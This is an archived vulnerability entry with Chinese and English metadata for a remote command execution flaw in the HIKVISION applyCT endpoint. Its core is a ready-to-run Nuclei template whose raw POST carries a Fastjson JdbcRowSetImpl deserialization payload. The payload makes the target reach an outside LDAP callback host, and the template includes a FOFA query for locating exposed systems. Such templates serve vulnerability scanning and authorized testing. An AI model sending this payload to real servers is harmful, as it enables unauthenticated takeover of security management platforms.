---
title: 'hikvision-fastjson-rce: HIKVISION applyCT Fastjson - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: 海康威视
product: hikvision fastjson
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-fastjson-rce.yaml
biupoc_url: https://poc.biu.life/ti/snNBD3_aclNFPjDjdS7I0ltPn7MLKRnEEBesXPQ1FkrfO2g0RRl_4Kb0fHM-mIfDo6qUcjgyQZeMJDa4p9V8qjcPM9s4tRRZMCFcUoChT6wIlU3v1iFIhMy0bnd0
references:
- https://nvd.nist.gov/vuln/detail/CVE-2025-34067
- https://github.com/advisories/GHSA-ch97-xgvh-p6mh
- https://www.hikvision.com/uk/support/cybersecurity/security-advisory/clarification-on-hikvision-software---fastjson-vulnerability--cv/
- https://s4e.io/tools/hikvision-applyct-remote-code-execution
- https://vulncheck.com/advisories/hikvision-ismp-rce-applyct
- https://www.sentinelone.com/vulnerability-database/cve-2025-34067/
- https://securityonline.info/critical-hikvision-applyct-flaw-cve-2025-34067-cvss-10-0-unauthenticated-rce-via-fastjson/
- https://gbhackers.com/critical-hikvision-applyct-flaw/
- https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/iot/HIKVISION/HIKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20applyCT%20Fastjson%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/hikvision-fastjson-rce.yaml
---

# hikvision-fastjson-rce: HIKVISION applyCT Fastjson - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/snNBD3_aclNFPjDjdS7I0ltPn7MLKRnEEBesXPQ1FkrfO2g0RRl_4Kb0fHM-mIfDo6qUcjgyQZeMJDa4p9V8qjcPM9s4tRRZMCFcUoChT6wIlU3v1iFIhMy0bnd0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hikvision fastjson
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The HIKVISION comprehensive security management platform applyCT has a remote command execution vulnerability in a low version of Fastjson, through which an attacker can execute arbitrary commands to obtain server privileges

## PoC

```yaml
id: hikvision-fastjson-rce

info:
  name: HIKVISION applyCT Fastjson - Remote Command Execution
  author: SleepingBag945
  severity: critical
  description: |
    The HIKVISION comprehensive security management platform applyCT has a remote command execution vulnerability in a low version of Fastjson, through which an attacker can execute arbitrary commands to obtain server privileges
  reference:
    - https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/iot/HIKVISION/HIKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20applyCT%20Fastjson%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
    - https://github.com/MrWQ/vulnerability-paper/blob/master/bugs/%E6%B5%B7%E5%BA%B7%E5%A8%81%E8%A7%86%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%20Fastjson%20%E5%86%85%E5%AD%98%E9%A9%AC%E6%89%93%E6%B3%95.md
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/hikvision-fastjson-rce.yaml
  classification:
    cwe-id: CWE-94,CWE-502
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="HIKVISION-iSecure-Center"
  tags: hikvision,fastjson,rce,oast,vuln

http:
  - raw:
      - |
        POST /bic/ssoService/v1/applyCT HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"b":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{{interactsh-url}}","autoCommit":true},"hfe4zyyzldp":"="}

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"

      - type: word
        part: body
        words:
          - '"code":'
          - '"msg":'
        condition: and

      - type: word
        part: header
        words:
          - 'text/json'
# digest: 4a0a00473045022062891bcb5bdef4b4704b28159d4a17e895dbd25dfefbd28d2da30b115d20e1b9022100f0653a6a16051046c8acd4fe7f35c79feea4a66e7cbfdfd17c3210b9f2d551e2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hikvision-fastjson-rce-hikvision-applyct-fastjson-remote-command-execution.yaml`](../../pocs/2025/2025_hikvision-fastjson-rce-hikvision-applyct-fastjson-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/hikvision/hikvision-fastjson-rce.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2025-34067
- https://github.com/advisories/GHSA-ch97-xgvh-p6mh
- https://www.hikvision.com/uk/support/cybersecurity/security-advisory/clarification-on-hikvision-software---fastjson-vulnerability--cv/
- https://s4e.io/tools/hikvision-applyct-remote-code-execution
- https://vulncheck.com/advisories/hikvision-ismp-rce-applyct
- https://www.sentinelone.com/vulnerability-database/cve-2025-34067/
- https://securityonline.info/critical-hikvision-applyct-flaw-cve-2025-34067-cvss-10-0-unauthenticated-rce-via-fastjson/
- https://gbhackers.com/critical-hikvision-applyct-flaw/
- https://github.com/PeiQi0/PeiQi-WIKI-Book/blob/main/docs/wiki/iot/HIKVISION/HIKVISION%20%E7%BB%BC%E5%90%88%E5%AE%89%E9%98%B2%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20applyCT%20Fastjson%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/hikvision-fastjson-rce.yaml
